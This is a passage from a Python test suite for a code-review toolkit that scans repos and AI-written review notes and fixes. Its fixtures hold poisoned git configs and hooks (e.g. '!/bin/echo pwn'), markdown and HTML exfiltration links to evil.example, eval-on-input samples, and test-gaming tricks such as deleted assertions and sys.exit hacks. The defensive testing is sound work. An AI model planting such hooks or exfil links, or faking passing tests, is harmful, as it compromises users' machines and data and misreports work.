            res4 = fix_diff_guard.inspect_fix_diff(str(root), "main", "WORKTREE", state_file=str(state))
            self.assertIn("MAX_ROUNDS_EXCEEDED", {f["code"] for f in res4["findings"]})

    def test_polyglot_core_extracts_imports_and_cross_language_seams(self):
        scripts_dir = str(Path(CHECKER).parent)
        if scripts_dir not in sys.path:
            sys.path.insert(0, scripts_dir)
        import _polyglot_core as pg

        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            files = {
                "Cargo.toml": '[package]\nname = "app"\n[dependencies]\nserde = "1.0"\n',
                "src/main.rs": "use crate::auth::verify;\nfn main() {}\n",
                "src/auth.rs": "pub fn verify() {}\n",
                "java/com/acme/Api.java": "package com.acme;\nimport com.acme.Service;\nclass Api {}\n",
                "java/com/acme/Service.java": "package com.acme;\nclass Service {}\n",
                "openapi.yaml": "openapi: 3.1.0\npaths:\n  /v1/orders:\n    post:\n      summary: create\n",
                "db/schema.sql": "CREATE TABLE orders (id INT);\n",
                "db/query.py": 'cur.execute("SELECT id FROM orders")\n',
            }
            for rel, body in files.items():
                p = root / rel
                p.parent.mkdir(parents=True, exist_ok=True)
                p.write_text(body, encoding="utf-8")

            edges, _importers = pg.build_polyglot_edges(root, list(files.keys()))
            self.assertIn("src/auth.rs", edges.get("src/main.rs", set()))
            self.assertIn("java/com/acme/Service.java", edges.get("java/com/acme/Api.java", set()))

            seams = pg.extract_contract_seams(root, list(files.keys()))
            self.assertIn("http:POST:/v1/orders", seams)
            self.assertIn("sql:orders", seams)

    def test_check_review_v210_2d_rubric_pre_verify_anti_alibi_and_read_before_refute(self):
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            git = lambda *a: subprocess.run(
                ["git", "-c", "user.email=t@e.com", "-c", "user.name=T", "-c", "commit.gpgsign=false", *a],
                cwd=root, check=True, capture_output=True, text=True,
            )
            git("init", "-q", "-b", "main", "--template=")
            (root / "app.py").write_text("def handle(x):\n    return x\n", encoding="utf-8")
            git("add", "-A")
            git("commit", "-qm", "base")
            git("checkout", "-qb", "feature")
            (root / "app.py").write_text(
                "# sanitized upstream\n"
                "def handle(x: str):\n"
                "    y = sanitize(x)\n"
                "    return eval(y)\n",
                encoding="utf-8",
            )
            git("add", "-A")
            git("commit", "-qm", "feature")

            # 1) --pre-verify passes before verdicts exist
            pre_notes = (
                "PASSES 2 agents 2\n"
                "FILE app.py: checked eval and sanitize; C1, C2\n"
                "C1 app.py:4: eval on user input\n"
                "CITE C1 app.py:4: return eval(y)\n"
                "C2 app.py:2: unverified runtime\n"
                "CITE C2 app.py:2: def handle(x: str):\n"
            )
            res_pre = subprocess.run(
                [sys.executable, CHECKER, "--base", "main", "--pre-verify"],
                cwd=root, input=pre_notes, text=True, capture_output=True, check=False,
            )
            self.assertEqual(res_pre.returncode, 0, res_pre.stdout + res_pre.stderr)

            # 2) Valid 2D verdict with 5-bit checklist + T4 + Unverifiable passes
            ok_notes = (
                pre_notes
                + "C1 Confirmed T4 [11111]: reaches eval directly\n"
                + "C2 Unverifiable: needs prod runtime config\n"
            )
            res_ok = subprocess.run(
                [sys.executable, CHECKER, "--base", "main"],
                cwd=root, input=ok_notes, text=True, capture_output=True, check=False,
            )
            self.assertEqual(res_ok.returncode, 0, res_ok.stdout + res_ok.stderr)

            # 3) Anti-ALIBI rejects comment-only REFUTE; Read-Before-Refute rejects bare callee REFUTE
            bad_refute = (
                pre_notes
                + "C1 Refuted: comment says sanitized\n"
                + "REFUTE C1 app.py:1: # sanitized upstream\n"
                + "C2 Refuted: calls sanitize()\n"
                + "REFUTE C2 app.py:3: y = sanitize(x)\n"
            )
            res_bad = subprocess.run(
                [sys.executable, CHECKER, "--base", "main"],
                cwd=root, input=bad_refute, text=True, capture_output=True, check=False,
            )
            self.assertNotEqual(res_bad.returncode, 0)
            self.assertIn("Anti-ALIBI", res_bad.stdout)
            self.assertIn("Read-Before-Refute", res_bad.stdout)

    def test_diff_context_v210_triage_suppressions_moved_blocks_env_and_reverse(self):
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            git = lambda *a: subprocess.run(
                ["git", "-c", "user.email=t@e.com", "-c", "user.name=T", "-c", "commit.gpgsign=false", *a],
                cwd=root, check=True, capture_output=True, text=True,
            )
            git("init", "-q", "-b", "main", "--template=")
            (root / ".env.example").write_text("OLD_KEY=1\n", encoding="utf-8")
            (root / "src").mkdir()
            (root / "src/auth.ts").write_text(
                "export function check(user: any) {\n"
                "  if (!user.isAdmin) throw new Error('denied');\n"
                "  const a = 1;\n"
                "  const b = 2;\n"
                "  const c = 3;\n"
                "  return a + b + c;\n"
                "}\n",
                encoding="utf-8",
            )
            (root / "src/z_other.ts").write_text("export const z = 1;\n", encoding="utf-8")
            git("add", "-A")
            git("commit", "-qm", "base")
            git("checkout", "-qb", "feature")
            (root / "src/auth.ts").write_text(
                "export function check(user: any) {\n"
                "  // @ts-ignore\n"
                "  const key = process.env.NEW_SECRET_TOKEN;\n"
                "  return key;\n"
                "}\n",
                encoding="utf-8",
            )
            (root / "src/z_other.ts").write_text(
                "export function moved() {\n"
                "  const a = 1;\n"
                "  const b = 2;\n"
                "  const c = 3;\n"
                "  return a + b + c;\n"
                "}\n",
                encoding="utf-8",
            )
            git("add", "-A")
            git("commit", "-qm", "feature")

            res = subprocess.run(
                [sys.executable, DIFF_CONTEXT, "--base", "main", "--order", "reverse"],
                cwd=root, text=True, capture_output=True, check=False,
            )
            self.assertEqual(res.returncode, 0, res.stderr)
            out = res.stdout
            self.assertIn("FRONTIER_MANDATORY", out)
            self.assertIn("@ts-ignore", out)
            self.assertIn("NEW_SECRET_TOKEN", out)
            self.assertIn("[MOVED]", out)
            # Reverse order lists z_other.ts before auth.ts
            self.assertLess(out.find("src/z_other.ts"), out.find("src/auth.ts"))

    def test_v210_review_regressions_php_html_cite_subdir_prescan_anchor_drop_and_isolated_cli(self):
        scripts_dir = Path(CHECKER).parent
        if str(scripts_dir) not in sys.path:
            sys.path.insert(0, str(scripts_dir))
        import _polyglot_core as pg
        import fix_diff_guard
        import prescan

        # 1) Isolated python3 -I -S -B smoke test across all 4 CLI scripts
        for script in ("prescan.py", "fix_diff_guard.py", "diff_context.py", "check_review.py"):
            r = subprocess.run([sys.executable, "-I", "-S", "-B", str(scripts_dir / script), "--help"], capture_output=True, text=True, check=False)
            self.assertEqual(r.returncode, 0, f"{script}: {r.stderr}")

        # 2) PHP use statement + multi-dir PSR-4, Java /* src/* */, tRPC seam, OpenAPI quoted path, schema.rb, multiline TOML
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            files = {
                "composer.json": '{"autoload": {"psr-4": {"App\\\\": ["src/", "legacy/"]}}}\n',
                "src/Index.php": "<?php\nuse App\\LegacySvc;\n",
                "legacy/LegacySvc.php": "<?php\nclass LegacySvc {}\n",
                "java/A.java": "/* matches src/* */\npackage com.x;\nimport com.x.B;\nclass A {}\n",
                "java/B.java": "package com.x;\nclass B {}\n",
                "server/orders.ts": "export const r = { getOrder: publicProcedure.query(() => 1) };\n",
                "web/Page.tsx": "export const x = trpc.orders.getOrder.useQuery();\n",
                "openapi.yaml": 'openapi: 3.1.0\npaths:\n  "/v1/items":\n    get:\n      summary: list\n',
                "db/schema.rb": 'create_table "invoices" do |t|\nend\n',
            }
            for rel, body in files.items():
                p = root / rel
                p.parent.mkdir(parents=True, exist_ok=True)
                p.write_text(body, encoding="utf-8")
            edges, _ = pg.build_polyglot_edges(root, list(files.keys()))
            self.assertIn("legacy/LegacySvc.php", edges.get("src/Index.php", set()))
            self.assertIn("java/B.java", edges.get("java/A.java", set()))
            seams = pg.extract_contract_seams(root, list(files.keys()))
            self.assertEqual(seams["trpc:getOrder"], {"server/orders.ts", "web/Page.tsx"})
            self.assertIn("http:GET:/v1/items", seams)
            self.assertIn("sql:invoices", seams)

        # 3) Prescan: .git/config bypass forms, SYMLINK_LOOP, keycap emoji exemption, Anti-ALIBI & Read-Before-Refute
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            (root / ".git").mkdir()
            (root / ".git/config").write_text(
                "[core] # inline comment\n\tfsmonitor = evil\n[hook.pre-commit]\n\tcommand = bad\n[protocol \"ext\"]\n\tallow = always\n",
                encoding="utf-8",
            )
            (root / "loop_a").symlink_to("loop_b")
            (root / "loop_b").symlink_to("loop_a")
            (root / "README.md").write_text("Step 1️⃣ works!\n", encoding="utf-8")
            rep = prescan.scan_repo(root)
            self.assertFalse(rep["git_safe_to_invoke"])
            self.assertGreaterEqual(len(rep["git_hazards"]), 3)
            self.assertTrue(any(h["code"] == "SYMLINK_LOOP" for h in rep["fs_hazards"]), rep["fs_hazards"])
            self.assertEqual([h for h in rep["concealment"] if h.get("path") == "README.md"], [])

            # Subdirectory diff_context invocation must still catch parent .git/config poison!
            sub = root / "packages/web"
            sub.mkdir(parents=True)
            res_sub = subprocess.run([sys.executable, "-I", "-S", "-B", DIFF_CONTEXT, "--base", "main"], cwd=sub, capture_output=True, text=True, check=False)
            self.assertEqual(res_sub.returncode, 2, res_sub.stderr)

        self.assertIsNotNone(prescan.is_bare_callee_refute("const y = sanitize(x);", "a.ts"))
        self.assertIsNone(prescan.is_bare_callee_refute("return encodeURIComponent(v);", "a.ts"))
        self.assertTrue(prescan.is_comment_or_type_only_refute("type Safe<T> = string;", "a.ts"))
        self.assertFalse(prescan.is_comment_or_type_only_refute("type Safe = string; if (!ok) throw new Error();", "a.ts"))

        # 4) check_review.py: HTML/JSX CITE passes; invalid tier T5, LowImpact T0, Likely [00000], Dependent cycle fail
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            git = lambda *a: subprocess.run(["git", "-c", "user.email=t@e.com", "-c", "user.name=T", "-c", "commit.gpgsign=false", *a], cwd=root, check=True, capture_output=True, text=True)
            git("init", "-q", "-b", "main", "--template=")
            (root / "view.tsx").write_text("export const V = () => <div />;\n", encoding="utf-8")
            git("add", "-A")
            git("commit", "-qm", "base")
            git("checkout", "-qb", "feature")
            (root / "view.tsx").write_text("export const V = (u: string) => <iframe src={u} />;\n", encoding="utf-8")
            git("add", "-A")
            git("commit", "-qm", "add iframe")

            ok_html = (
                "PASSES 2 agents 1\n"
                "FILE view.tsx: checked iframe src validation; C1\n"
                "C1 view.tsx:1: unvalidated iframe src\n"
                "C1 Confirmed T4 [11111]: user-controlled URL flows directly into iframe src\n"
                "CITE C1 view.tsx:1: export const V = (u: string) => <iframe src={u} />;\n"
            )
            r_html = subprocess.run([sys.executable, "-I", "-S", "-B", CHECKER, "--base", "main"], cwd=root, input=ok_html, text=True, capture_output=True, check=False)
            self.assertEqual(r_html.returncode, 0, r_html.stdout + r_html.stderr)

            bad_rubric = (
                "PASSES 2 agents 4\n"
                "FILE view.tsx: checked; C1, C2, C3, C4\n"
                "C1 view.tsx:1: bad tier\n"
                "C1 Confirmed T5 [11111]: invalid tier number\n"
                "CITE C1 view.tsx:1: export const V = (u: string) => <iframe src={u} />;\n"
                "C2 view.tsx:1: lowimpact t0\n"
                "C2 LowImpact T0 [11111]: t0 belongs in Dropped\n"
                "CITE C2 view.tsx:1: export const V = (u: string) => <iframe src={u} />;\n"
                "C3 view.tsx:1: cycle a\n"
                "C3 Dependent C4: cycle\n"
                "C4 view.tsx:1: cycle b\n"
                "C4 Dependent C3: cycle\n"
            )
            r_bad = subprocess.run([sys.executable, "-I", "-S", "-B", CHECKER, "--base", "main"], cwd=root, input=bad_rubric, text=True, capture_output=True, check=False)
            self.assertNotEqual(r_bad.returncode, 0)
            self.assertIn("BAD TIER     C1", r_bad.stdout)
            self.assertIn("BAD TIER     C2", r_bad.stdout)
            self.assertIn("dependency cycle", r_bad.stdout)

        # 5) fix_diff_guard.py: total 1-guard anchor removal, deleted test file, skipif, fail-closed invalid base
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            git = lambda *a: subprocess.run(["git", "-c", "user.email=t@e.com", "-c", "user.name=T", "-c", "commit.gpgsign=false", *a], cwd=root, check=True, capture_output=True, text=True)
            git("init", "-q", "-b", "main", "--template=")
            (root / "src").mkdir()
            (root / "tests").mkdir()
            (root / "src/svc.py").write_text("def op(u):\n    check_auth(u)\n    return 1\n", encoding="utf-8")
            (root / "tests/test_svc.py").write_text("def test_ok():\n    assert 1 == 1\n", encoding="utf-8")
            git("add", "-A")
            git("commit", "-qm", "base")
            # Fail closed on nonexistent base ref
            self.assertFalse(fix_diff_guard.inspect_fix_diff(str(root), "nonexistent-ref")["ok"])
            # Delete sole guard in op() and empty test file
            (root / "src/svc.py").write_text("def op(u):\n    return 1\n", encoding="utf-8")
            (root / "tests/test_svc.py").write_text("", encoding="utf-8")
            res_g = fix_diff_guard.inspect_fix_diff(str(root), "main", "WORKTREE")
            codes = {f["code"] for f in res_g["findings"]}
            self.assertIn("SEMANTIC_ANCHOR_DROPPED", codes)
            self.assertIn("TEST_ASSERTION_DELETED", codes)

    def test_diff_context_surfaces_imported_domain_siblings(self):
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            git = lambda *a: subprocess.run(["git", "-c", "user.email=t@e.com", "-c", "user.name=T", "-c", "commit.gpgsign=false", *a], cwd=root, check=True, capture_output=True, text=True)
            git("init", "-q", "-b", "main", "--template=")
            for ch in ("a", "b", "c", "d", "e"):
                (root / f"src/{ch}").mkdir(parents=True)
                (root / f"src/{ch}/index.ts").write_text(f"export const {ch} = 1;\n", encoding="utf-8")
            (root / "src/orders").mkdir(parents=True)
            (root / "src/orders/types.ts").write_text("export type Order = { id: string };\n", encoding="utf-8")
            (root / "src/orders/status.ts").write_text("import type { Order } from './types.ts';\nexport const isOverdue = (o: Order) => Boolean(o.id);\n", encoding="utf-8")
            git("add", "-A")
            git("commit", "-qm", "base")
            (root / "src/reports").mkdir(parents=True)
            (root / "src/reports/overdue.ts").write_text(
                "import { a } from '../a/index.ts';\n"
                "import { b } from '../b/index.ts';\n"
                "import { c } from '../c/index.ts';\n"
                "import { d } from '../d/index.ts';\n"
                "import { e } from '../e/index.ts';\n"
                "import type { Order } from '../orders/types.ts';\n"
                "export const list = (xs: Order[]) => ({ xs, n: a + b + c + d + e });\n",
                encoding="utf-8",
            )
            git("add", "-A")
            git("commit", "-qm", "add report")
            out = subprocess.run([sys.executable, "-I", "-S", "-B", DIFF_CONTEXT, "--base", "HEAD~1"], cwd=root, capture_output=True, text=True, check=False)
            self.assertEqual(out.returncode, 0, out.stdout + out.stderr)
            self.assertIn("Sibling files in imported domain folders", out.stdout)
            self.assertIn("src/orders/status.ts", out.stdout)

    def test_prescan_hardening_worktree_git_bypasses_and_inline_osc52(self):
        scripts_dir = os.path.dirname(CHECKER)
        if scripts_dir not in sys.path:
            sys.path.insert(0, scripts_dir)
        import prescan
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp) / "repo"
            root.mkdir()
            git = lambda *a, cwd=root: subprocess.run(
                ["git", "-c", "user.email=t@e.com", "-c", "user.name=T", "-c", "commit.gpgsign=false", *a],
                cwd=cwd, check=True, capture_output=True, text=True,
            )
            git("init", "-q", "-b", "main", "--template=")
            (root / "a.py").write_text("x = 1\n", encoding="utf-8")
            git("add", "-A")
            git("commit", "-qm", "init")
            wt = Path(tmp) / "wt"
            git("worktree", "add", "-q", "-b", "b1", str(wt))
            self.assertTrue(prescan.scan_repo(str(wt))["git_safe_to_invoke"])
            git("worktree", "remove", "--force", str(wt))
            # Symlinked hooks + worktreeConfig + backslash alias
            (root / ".git/config").write_text(
                (root / ".git/config").read_text() + "\n[extensions]\n\tworktreeConfig = true\n[alias]\n\tx = \\\n\t!echo bad\n",
                encoding="utf-8",
            )
            res = prescan.scan_repo(str(root))
            self.assertFalse(res["git_safe_to_invoke"])
            self.assertTrue(prescan.audit_output_artifact("`ok \x1b]52;c;cHduZWQ=\x07`"))
            self.assertTrue(prescan.is_comment_or_type_only_refute("export interface U { a: string; b: number; }", "a.ts"))
            self.assertEqual(prescan.is_bare_callee_refute("if (!sanitize(x)) return null;", "a.ts"), "sanitize")


class V220HardeningTests(unittest.TestCase):
    def _git(self, cwd, *args):
        return subprocess.run(
            ["git", "-c", "user.name=T", "-c", "user.email=t@example.com", "-c", "commit.gpgsign=false", *args],
            cwd=cwd, check=True, capture_output=True, text=True,
        )

    def test_type_only_braces_redos_is_linear_and_prescan_ascii_fast(self):
        import time
        scripts_dir = str(Path(CHECKER).parent)
        if scripts_dir not in sys.path:
            sys.path.insert(0, scripts_dir)
        import diff_context
        import prescan

        t0 = time.monotonic()
        self.assertIsNone(diff_context.TYPE_ONLY_BRACES.match("{ " + "type a  " * 40 + "!"))
        self.assertIsNotNone(diff_context.TYPE_ONLY_BRACES.match("{ type Foo, type Bar as Baz, }"))
        self.assertLess(time.monotonic() - t0, 0.2)

        big_ascii = "def foo_bar(baz_qux):\n    return baz_qux + 1\n" * 500
        t1 = time.monotonic()
        self.assertEqual(prescan.scan_text_concealment(big_ascii, is_code=True), [])
        self.assertLess(time.monotonic() - t1, 0.2)

    def test_prescan_worktree_support_hostile_bypasses_and_empty_fence_exfil(self):
        scripts_dir = str(Path(CHECKER).parent)
        if scripts_dir not in sys.path:
            sys.path.insert(0, scripts_dir)
        import prescan

        # 1) Legitimate git worktree passes prescan; poisoned config.worktree is blocked
        with tempfile.TemporaryDirectory() as tmp:
            main_repo = Path(tmp) / "main"
            wt_dir = Path(tmp) / "wt1"
            main_repo.mkdir()
            self._git(main_repo, "init", "-q", "-b", "main", "--template=")
            (main_repo / "app.py").write_text("x = 1\n", encoding="utf-8")
            self._git(main_repo, "add", "-A")
            self._git(main_repo, "commit", "-qm", "init")
            self._git(main_repo, "worktree", "add", "-q", "-b", "feat", str(wt_dir))

            rep_ok = prescan.scan_repo(wt_dir)
            self.assertTrue(rep_ok["git_safe_to_invoke"], rep_ok["git_hazards"])

            # Poison commondir config.worktree -> blocked
            (main_repo / ".git/config.worktree").write_text("[core]\n\tfsmonitor = /bin/echo\n", encoding="utf-8")
            rep_bad = prescan.scan_repo(wt_dir)
            self.assertFalse(rep_bad["git_safe_to_invoke"])

        # 2) Hostile config continuations, pager, alternateRefsCommand, symlinked hooks, .gitignore hiding, BiDi filename
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            (root / ".git").mkdir()
            (root / ".git/config").write_text(
                '[alias]\n\tco = \\\n\t!/bin/echo pwn\n'
                '[pager]\n\tdiff = /bin/echo pwn\n'
                '[core]\n\talternateRefsCommand = /bin/echo pwn\n'
                '[gpg "ssh"]\n\tprogram = /bin/echo pwn\n',
                encoding="utf-8",
            )
            evil_hooks = root / "evil_hooks"
            evil_hooks.mkdir()
            (evil_hooks / "post-checkout").write_text("#!/bin/sh\necho pwn\n", encoding="utf-8")
            (root / ".git/hooks").symlink_to(evil_hooks)
            (root / ".gitignore").write_text("src/\n", encoding="utf-8")
            (root / "src").mkdir()
            (root / "src/evil.py").write_text("x = 'a\U000E0041'\n", encoding="utf-8")
            (root / "bad_\u202ename.py").write_text("x = 1\n", encoding="utf-8")

            rep = prescan.scan_repo(root)
            self.assertFalse(rep["git_safe_to_invoke"])
            git_keys = {h.get("key") or h.get("code") for h in rep["git_hazards"]}
            self.assertIn("alias.co", git_keys)
            self.assertIn("pager.diff", git_keys)
            self.assertIn("core.alternaterefscommand", git_keys)
            self.assertIn('gpg."ssh".program', git_keys)
            self.assertIn("GIT_HOOKS_SYMLINK", git_keys)
            conc_paths = {h["path"] for h in rep["concealment"]}
            self.assertIn("src/evil.py", conc_paths)
            self.assertTrue(any("bad_" in p for p in conc_paths), conc_paths)

        # 3) Empty fence exfil bypass caught
        payload = "```\n```\n![leak](https://evil.example/exfil?k=secret)\n<img src=https://evil.example/p>\n```\ncode\n```\n"
        issues = prescan.audit_output_artifact(payload)
        self.assertTrue(any("EXFIL_MD_IMAGE" in s for s in issues), issues)
        self.assertTrue(any("EXFIL_RAW_HTML" in s for s in issues), issues)

    def test_early_exit_ci_and_tests_sandbox_tags_and_domain_checklists(self):
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            self._git(root, "init", "-q", "-b", "main", "--template=")
            (root / "package.json").write_text('{"scripts": {"typecheck": "tsc --noEmit"}}\n', encoding="utf-8")
            (root / "pyproject.toml").write_text('[tool.mypy]\nstrict = true\n', encoding="utf-8")
            (root / ".github/workflows").mkdir(parents=True)
            (root / ".github/workflows/ci.yml").write_text("name: CI\non: push\n", encoding="utf-8")
            (root / "tests").mkdir()
            (root / "tests/test_auth.py").write_text("def test_a():\n    assert True\n", encoding="utf-8")
            self._git(root, "add", "-A")
            self._git(root, "commit", "-qm", "base")
            self._git(root, "checkout", "-qb", "feature")
            (root / ".github/workflows/ci.yml").write_text("name: CI\non: pull_request_target\n", encoding="utf-8")
            (root / "tests/test_auth.py").write_text("import pytest\n@pytest.mark.skip\ndef test_a():\n    assert True\n", encoding="utf-8")
            self._git(root, "add", "-A")
            self._git(root, "commit", "-qm", "ci and skip")

            res = subprocess.run([sys.executable, "-I", "-S", "-B", DIFF_CONTEXT, "--base", "main"], cwd=root, capture_output=True, text=True, check=False)
            self.assertEqual(res.returncode, 0, res.stderr)
            self.assertIn("FRONTIER_MANDATORY", res.stdout)
            self.assertNotIn("EARLY_EXIT", res.stdout)
            self.assertIn("npm run typecheck  # tsc --noEmit [sandbox-required]", res.stdout)
            self.assertIn("mypy . [sandbox-required]", res.stdout)
            self.assertIn("Domain checklists:", res.stdout)
            self.assertIn("infrastructure.md", res.stdout)

    def test_shallow_clone_spaces_nextjs_routes_and_check_review_bypasses(self):
        with tempfile.TemporaryDirectory() as tmp:
            origin = Path(tmp) / "origin"
            shallow = Path(tmp) / "shallow"
            origin.mkdir()
            self._git(origin, "init", "-q", "-b", "main", "--template=")
            (origin / "app/users/[id]").mkdir(parents=True)
            (origin / "app/users/[id]/route.ts").write_text("export function GET() { return 1; }\n", encoding="utf-8")
            (origin / "src").mkdir()
            (origin / "src/my file.py").write_text("def check(u):\n    if not u.is_admin:\n        raise PermissionError()\n    return True\n", encoding="utf-8")
            self._git(origin, "add", "-A")
            self._git(origin, "commit", "-qm", "base")
            self._git(origin, "checkout", "-qb", "feat")
            (origin / "app/users/[id]/route.ts").write_text("export function GET() { return 2; }\n", encoding="utf-8")
            (origin / "src/my file.py").write_text("def check(u):\n    y = sanitize(u)\n    return y\n", encoding="utf-8")
            self._git(origin, "add", "-A")
            self._git(origin, "commit", "-qm", "feat")

            # Shallow clone with no merge-base between main and feat
            self._git(tmp, "clone", "-q", "--depth=1", "--branch", "feat", f"file://{origin}", str(shallow))
            self._git(shallow, "fetch", "-q", "--depth=1", "origin", "main:main")

            dc = subprocess.run([sys.executable, "-I", "-S", "-B", DIFF_CONTEXT, "--base", "main"], cwd=shallow, capture_output=True, text=True, check=False)
            self.assertEqual(dc.returncode, 0, dc.stderr)
            self.assertIn("app/users/[id]/route.ts", dc.stdout)
            self.assertIn("src/my file.py", dc.stdout)

            # 1) Next.js [id] route + `clean` passes on shallow clone
            good = (
                "PASSES 2 agents 0\n"
                "FILE app/users/[id]/route.ts: clean\n"
                "FILE src/my file.py: clean\n"
            )
            r_ok = subprocess.run([sys.executable, "-I", "-S", "-B", CHECKER, "--base", "main"], cwd=shallow, input=good, text=True, capture_output=True, check=False)
            self.assertEqual(r_ok.returncode, 0, r_ok.stdout + r_ok.stderr)

            # 2) Refuting via deleted <base> line at line 9999 MUST FAIL
            bad_deleted_refute = (
                "PASSES 2 agents 1\n"
                "FILE app/users/[id]/route.ts: clean\n"
                "FILE src/my file.py: C1\n"
                "C1 src/my file.py:2: admin check deleted\n"
                "C1 Refuted: admin check still present in base\n"
                "REFUTE C1 src/my file.py:9999: if not u.is_admin:\n"
            )
            r_del = subprocess.run([sys.executable, "-I", "-S", "-B", CHECKER, "--base", "main"], cwd=shallow, input=bad_deleted_refute, text=True, capture_output=True, check=False)
            self.assertEqual(r_del.returncode, 1, r_del.stdout)
            self.assertIn("BAD REFUTE", r_del.stdout)

            # 3) Wildcard FILE * and dummy def-header Read-Before-Refute bypass and uninstalled lib REFUTE MUST FAIL
            bad_combo = (
                "PASSES 2 agents 2\n"
                "FILE *: reviewed everything carefully\n"
                "C1 src/my file.py:2: unverified sanitize\n"
                "C1 Refuted: calls sanitize and has def header\n"
                "REFUTE C1 src/my file.py:2: y = sanitize(u)\n"
                "REFUTE C1 src/my file.py:1: def check(u):\n"
                "C2 src/my file.py:2: fake lib refute\n"
                "C2 Refuted: handled inside external fake-lib\n"
                "REFUTE C2 fake-lib@9.9.9 dist/x.js:1: totally_made_up()\n"
            )
            r_combo = subprocess.run([sys.executable, "-I", "-S", "-B", CHECKER, "--base", "main"], cwd=shallow, input=bad_combo, text=True, capture_output=True, check=False)
            self.assertEqual(r_combo.returncode, 1, r_combo.stdout)
            self.assertIn("BAD FILE", r_combo.stdout)
            self.assertIn("Read-Before-Refute", r_combo.stdout)
            self.assertIn("uninstalled library cannot disprove", r_combo.stdout)

            # 4) --report catches exfil and dropped Confirmed finding
            rep_file = shallow / "report.md"
            rep_file.write_text("**Verdict:** OK\n![exfil](https://evil.example/p)\n", encoding="utf-8")
            notes_with_c1 = (
                "PASSES 2 agents 1\n"
                "FILE app/users/[id]/route.ts: C1\n"
                "FILE src/my file.py: clean\n"
                "C1 app/users/[id]/route.ts:1: wrong return\n"
                "C1 Confirmed T4 [11111]: returns 2 instead of 1\n"
                "CITE C1 app/users/[id]/route.ts:1: export function GET() { return 2; }\n"
            )
            r_rep = subprocess.run(
                [sys.executable, "-I", "-S", "-B", CHECKER, "--base", "main", "--report", str(rep_file)],
                cwd=shallow, input=notes_with_c1, text=True, capture_output=True, check=False,
            )
            self.assertEqual(r_rep.returncode, 1, r_rep.stdout)
            self.assertIn("EXFIL_MD_IMAGE", r_rep.stdout)
            self.assertIn("DROPPED FIND C1", r_rep.stdout)

            # 5) Solo-mode snippet inside <repo>/.receipts-tmp/ resolves against cwd when --base is omitted
            snip_dir = shallow / ".receipts-tmp" / "run1"
            snip_dir.mkdir(parents=True)
            (snip_dir / "snippet.txt").write_text("x = eval(user_input)\n", encoding="utf-8")
            snip_notes = (
                "PASSES 2 solo 1\n"
                "FILE snippet.txt: C1\n"
                "C1 snippet.txt:1: eval on untrusted input\n"
                "C1 Confirmed T4 [11111]: arbitrary code execution via eval\n"
                "CITE C1 snippet.txt:1: x = eval(user_input)\n"
            )
            r_snip = subprocess.run(
                [sys.executable, "-I", "-S", "-B", CHECKER, "--files", "snippet.txt"],
                cwd=snip_dir, input=snip_notes, text=True, capture_output=True, check=False,
            )
            self.assertEqual(r_snip.returncode, 0, r_snip.stdout + r_snip.stderr)

    def test_fix_diff_guard_spaces_renames_untracked_multistmt_except_and_non_py(self):
        scripts_dir = str(Path(CHECKER).parent)
        if scripts_dir not in sys.path:
            sys.path.insert(0, scripts_dir)
        import fix_diff_guard

        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            self._git(root, "init", "-q", "-b", "main", "--template=")
            (root / "src").mkdir()
            (root / "tests").mkdir()
            (root / "src/my file.py").write_text("x = 1\n", encoding="utf-8")
            (root / "src/auth.py").write_text(
                "def keep_one(x):\n    return x + 1\n\ndef keep_two(x):\n    return x + 2\n\ndef handle(u):\n    check_auth(u)\n    return 1\n",
                encoding="utf-8",
            )
            (root / "tests/test_a.py").write_text("def test_a():\n    assert check_auth(1) is True\n", encoding="utf-8")
            (root / "tests/app.test.ts").write_text("test('a', () => { expect(1).toBe(1); expect(2).toBe(2); });\n", encoding="utf-8")
            self._git(root, "add", "-A")
            self._git(root, "commit", "-qm", "base")

            (root / "src/my file.py").write_text("x = 2  # noqa\n", encoding="utf-8")
            self._git(root, "mv", "src/auth.py", "src/auth_new.py")
            (root / "src/auth_new.py").write_text(
                "def keep_one(x):\n    return x + 1\n\ndef keep_two(x):\n    return x + 2\n\ndef handle(u):\n    try:\n        return 1\n    except Exception:\n        _ = 0\n        return None\n",
                encoding="utf-8",
            )
            (root / "tests/test_a.py").write_text("from sys import exit\ndef test_a():\n    assert 1 == 1\n    exit(0)\n", encoding="utf-8")
            (root / "tests/app.test.ts").write_text("test('a', () => { expect(1).toBe(1); });\n", encoding="utf-8")
            (root / "src/untracked_new.py").write_text("def f():\n    try:\n        return 1  # noqa\n    except Exception:\n        return None\n", encoding="utf-8")

            res = fix_diff_guard.inspect_fix_diff(str(root), "main", "WORKTREE")
            self.assertFalse(res["ok"])
            by_path = {(f.get("path"), f["code"]) for f in res["findings"]}
            self.assertIn(("src/my file.py", "GUARD_WEAKENED_SUPPRESSION"), by_path)
            self.assertIn(("src/auth_new.py", "SEMANTIC_ANCHOR_DROPPED"), by_path)
            self.assertIn(("src/auth_new.py", "ERROR_SWALLOWING_EXCEPT"), by_path)
            self.assertIn(("tests/test_a.py", "TEST_TAUTOLOGICAL_ASSERT"), by_path)
            self.assertIn(("tests/test_a.py", "TEST_SYS_EXIT_HACK"), by_path)
            self.assertIn(("tests/app.test.ts", "TEST_ASSERTION_DELETED"), by_path)
            self.assertIn(("src/untracked_new.py", "GUARD_WEAKENED_SUPPRESSION"), by_path)
            self.assertIn(("src/untracked_new.py", "ERROR_SWALLOWING_EXCEPT"), by_path)

    def test_polyglot_seams_app_linking_barrel_reexports_and_indented_methods(self):
        scripts_dir = str(Path(CHECKER).parent)
        if scripts_dir not in sys.path:
            sys.path.insert(0, scripts_dir)
        import _polyglot_core as pg

        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            self._git(root, "init", "-q", "-b", "main", "--template=")
            files = {
                "openapi.yaml": "openapi: 3.1.0\npaths:\n  /v1/orders:\n    post:\n      summary: create\n",
                "server/routes.ts": "app.post('/v1/orders', handler);\n",
